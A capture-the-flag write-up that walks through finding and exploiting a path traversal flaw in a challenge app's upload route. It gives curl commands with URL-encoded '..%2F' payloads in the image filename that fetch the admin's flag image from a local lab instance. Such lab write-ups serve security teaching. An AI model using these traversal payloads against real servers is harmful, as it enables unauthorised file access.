# Poastboard Flag

This is the exact discovery path for the Poastboard upload traversal flag.

## How I approached it
I started by extracting the challenge archive and examining the frontend templates.
- `templates/home.html` builds image URLs like `/uploads/${entry.author}/${entry.id}/${entry.image}`.
- The app clearly uses authenticated posts and serves uploaded images from that path.

That URL shape made the upload route the first place to probe.

## Confirming the behavior
I registered a normal account and created a minimal image post. This confirmed two important things:
1. posts are created via `/api/post`
2. the app serves uploaded images through `/uploads/{author}/{id}/{image}`

Once that was confirmed, I began probing upload paths.

## Payloads tried
### Known upload path test
```bash
curl -k -L -b cookie.txt \
  'http://127.0.0.1:9090/uploads/explorer123/2/image.png'
```
- result: normal post image served successfully

### Traversal probe to admin flag image
```bash
curl -k -L -b cookie.txt \
  'http://127.0.0.1:9090/uploads/explorer123/2/..%2F..%2Fadmin%2F1%2Fflag.png/' \
  -o admin_flag.png
```
- result: HTTP 200 OK
- returned data was a valid PNG file
- this proved the upload route could resolve `..` traversal encoded in the image name

### Root file probe
```bash
curl -k -L -b cookie.txt \
  'http://127.0.0.1:9090/uploads/explorer123/2/..%2F..%2F..%2F..%2Fflag.txt/'
```
- result: HTTP 404 Not Found
- the server did not allow direct traversal from this route to `/flag.txt`

## What worked
The key working path was:
- `/uploads/explorer123/2/..%2F..%2Fadmin%2F1%2Fflag.png/`

That path returned the flag image. It was the first successful path that used upload URL traversal and a likely internal account name (`admin`).

## Why it worked
From the source and the probe behavior:
- the app builds a filesystem path from the upload URL segments
- the `image` segment can contain encoded `..` sequences
- the server does not properly normalize or restrict that path
- `admin/1/flag.png` is reachable through the upload route

## Final result
The flag was obtained by abusing the upload URL format, injecting a URL-encoded traversal payload into the image filename, and targeting the internal admin upload path.

This writeup documents the exact payload and the confirmed output sequence that led to the flag.
